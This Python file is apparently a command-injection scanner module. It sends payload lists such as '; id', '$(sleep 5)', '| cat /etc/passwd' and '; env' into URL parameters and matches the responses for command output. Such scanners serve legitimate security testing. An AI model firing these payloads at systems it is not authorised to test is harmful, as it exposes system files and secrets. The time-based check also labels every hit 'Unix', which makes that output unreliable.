from __future__ import annotations

import logging
import re
import time
import urllib.parse
from typing import Any

from framework.adapters.vuln_base import VulnTestAdapter, VulnTestResult

logger = logging.getLogger(__name__)

UNIX_TIME_PAYLOADS: list[tuple[str, int]] = [
    ("; sleep 5", 5),
    ("| sleep 5", 5),
    ("`sleep 5`", 5),
    ("$(sleep 5)", 5),
    ("& sleep 5 &", 5),
    ("|| sleep 5", 5),
    ("&& sleep 5", 5),
    ("; ping -c 5 127.0.0.1", 5),
    ("| ping -c 5 127.0.0.1", 5),
]

WINDOWS_TIME_PAYLOADS: list[tuple[str, int]] = [
    ("& timeout /t 5 &", 5),
    ("| timeout /t 5", 5),
    ("& ping -n 5 127.0.0.1 &", 5),
]

BLIND_UNIX_PAYLOADS: list[str] = [
    "; whoami",
    "| whoami",
    "; id",
    "| id",
    "; cat /etc/hostname",
    "| cat /etc/hostname",
    "; echo CMDI_TEST",
    "| echo CMDI_TEST",
    "$(echo CMDI_TEST)",
    "`echo CMDI_TEST`",
]

BLIND_WINDOWS_PAYLOADS: list[str] = [
    "& whoami &",
    "| whoami",
    "& echo CMDI_TEST &",
    "| echo CMDI_TEST",
]

SEPARATOR_PAYLOADS: list[str] = [
    "; id",
    "| id",
    "|| id",
    "& id",
    "&& id",
    "`id`",
    "$(id)",
    "| cat /etc/passwd",
    "; cat /etc/passwd",
]

ENV_LEAK_PAYLOADS: list[str] = [
    "; env",
    "| env",
    "; echo $HOME",
    "| echo $HOME",
    "; echo $PATH",
    "| echo $PATH",
]

CMDI_OUTPUT_PATTERNS: list[re.Pattern[str]] = [
    re.compile(r"uid=\d+\([\w-]+\) gid=\d+\([\w-]+\)", re.I),
    re.compile(r"CMDI_TEST", re.I),
    re.compile(r"^root:.*:0:0:", re.I),
    re.compile(r"daemon:.*:1:1:", re.I),
    re.compile(r"bin:.*:2:2:", re.I),
    re.compile(r"NAME=.*VERSION=", re.I),
    re.compile(r"HOME=/[a-z]", re.I),
    re.compile(r"PATH=/[a-z]", re.I),
    re.compile(r"^[\w-]+\s+\d+\s+\d+\s+[\d.]+\s+[\d.]+\s+", re.I),
    re.compile(r"Linux.*\d+\.\d+\.\d+.*", re.I),
    re.compile(r"Microsoft Windows|Windows NT", re.I),
]

CMDI_SEPARATOR_NAMES = [
    "cmd", "command", "exec", "execute", "run", "shell",
    "ping", "traceroute", "nslookup", "dig", "host",
    "wget", "curl", "fetch", "download",
]


class CommandInjectionAdapter(VulnTestAdapter):
    capability_id = "command_injection_detection"
    tool_name = "cmdi"
    description = "Command Injection detection via time-based, blind, and output-based techniques"

    def _run_tests(self, target: str, timeout: int = 120, **kwargs: Any) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        params = self._get_params_dict(target)
        test_params = [k for k in params if k.lower() in CMDI_SEPARATOR_NAMES]

        if not test_params:
            test_params = list(params.keys())[:3]

        for param_name in test_params:
            logger.info("CMDI: testing parameter %s on %s", param_name, target)
            result = self._test_time_based(target, param_name, timeout)
            if result:
                results.append(result)
                continue

            result = self._test_output_based(target, param_name)
            if result:
                results.append(result)

            result = self._test_env_leak(target, param_name)
            if result:
                results.append(result)

        return results

    def _run_passive_tests(self, target: str, artifacts: list[dict[str, Any]], timeout: int = 120) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        for artifact in artifacts:
            body = artifact.get("response", "")
            if not body:
                continue
            
            for pattern in CMDI_OUTPUT_PATTERNS:
                if pattern.search(body):
                    results.append(VulnTestResult(
                        vulnerable=True,
                        vulnerability_type="Command Injection (Output-based)",
                        payload="N/A (Passive)",
                        parameter="unknown",
                        evidence=[{
                            "type": "command_output_detected",
                            "pattern": pattern.pattern,
                            "body_snippet": body[:500],
                        }],
                        confidence=0.85,
                        severity="critical",
                        request="Passive Analysis",
                        response=body[:2000],
                        status_code=artifact.get("status_code", 200),
                    ))
                    break
        return results

    def _extract_params(self, target: str) -> dict[str, str]:
        return super()._extract_params(target, fallback={"cmd": "id"}, param_filter=CMDI_SEPARATOR_NAMES)

    def _build_test_url(self, base_url: str, param_name: str, payload: str) -> str:
        parsed = urllib.parse.urlparse(base_url)
        current: dict[str, str] = dict(urllib.parse.parse_qsl(parsed.query))
        if not current:
            current = {param_name: "1"}
        current[param_name] = payload
        new_query = urllib.parse.urlencode(current)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _test_time_based(self, target: str, param_name: str, timeout: int) -> VulnTestResult | None:
        baseline_url = self._build_test_url(target, param_name, "1")
        baseline_start = time.monotonic()
        self._make_request(baseline_url, timeout=min(self._timeout, 5))
        baseline_time = time.monotonic() - baseline_start

        all_time_payloads = UNIX_TIME_PAYLOADS + WINDOWS_TIME_PAYLOADS
        for payload, expected_delay in all_time_payloads:
            if expected_delay * 2 > timeout:
                continue
            test_url = self._build_test_url(target, param_name, payload)
            test_start = time.monotonic()
            self._make_request(test_url, timeout=min(self._timeout + expected_delay + 2, timeout))
            test_time = time.monotonic() - test_start

            if test_time > baseline_time + expected_delay * 0.6:
                os_type = "Unix" if expected_delay <= 5 else "Windows"
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type=f"Command Injection (Time-based) - {os_type}",
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": "time_diff",
                        "baseline_seconds": round(baseline_time, 3),
                        "test_seconds": round(test_time, 3),
                        "expected_delay": expected_delay,
                    }],
                    confidence=0.85,
                    severity="critical",
                    request=f"GET {test_url}",
                    response=f"Response time: {test_time:.3f}s (baseline: {baseline_time:.3f}s)",
                    status_code=200,
                )
        return None

    def _test_output_based(self, target: str, param_name: str) -> VulnTestResult | None:
        all_blind = BLIND_UNIX_PAYLOADS + BLIND_WINDOWS_PAYLOADS
        for payload in all_blind:
            test_url = self._build_test_url(target, param_name, payload)
            status, body, _ = self._make_request(test_url, timeout=min(self._timeout, 10))
            if status == 0:
                continue

            for pattern in CMDI_OUTPUT_PATTERNS:
                if pattern.search(body):
                    curl = self._build_curl_command(test_url)
                    return VulnTestResult(
                        vulnerable=True,
                        vulnerability_type="Command Injection (Output-based)",
                        payload=payload,
                        parameter=param_name,
                        evidence=[{
                            "type": "command_output",
                            "pattern": pattern.pattern,
                            "body_snippet": self._extract_context(body, pattern.pattern, 200),
                        }],
                        confidence=0.9,
                        severity="critical",
                        request=f"GET {test_url}",
                        response=body[:2000],
                        status_code=status,
                        curl_command=curl,
                    )

            if "uid=" in body or "gid=" in body:
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="Command Injection (Output-based)",
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": "command_id_output",
                        "body_snippet": body[:500],
                    }],
                    confidence=0.95,
                    severity="critical",
                    request=f"GET {test_url}",
                    response=body[:2000],
                    status_code=status,
                )
        return None

    def _test_env_leak(self, target: str, param_name: str) -> VulnTestResult | None:
        for payload in ENV_LEAK_PAYLOADS:
            test_url = self._build_test_url(target, param_name, payload)
            status, body, _ = self._make_request(test_url, timeout=min(self._timeout, 10))
            if status == 0:
                continue

            env_indicators = 0
            for indicator in ["HOME=", "PATH=", "USER=", "LOGNAME=", "SHELL=", "PWD="]:
                if indicator in body:
                    env_indicators += 1

            if env_indicators >= 2:
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="Command Injection (Environment Leak)",
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": "env_leak",
                        "indicators_found": env_indicators,
                        "body_preview": body[:500],
                    }],
                    confidence=0.85,
                    severity="high",
                    request=f"GET {test_url}",
                    response=body[:2000],
                    status_code=status,
                )
        return None

    @staticmethod
    def _extract_context(text: str, pattern: str, window: int = 100) -> str:
        match = re.search(pattern, text, re.I)
        if not match:
            return text[:window]
        start = max(0, match.start() - window)
        end = min(len(text), match.end() + window)
        prefix = "..." if start > 0 else ""
        suffix = "..." if end < len(text) else ""
        return f"{prefix}{text[start:end]}{suffix}"
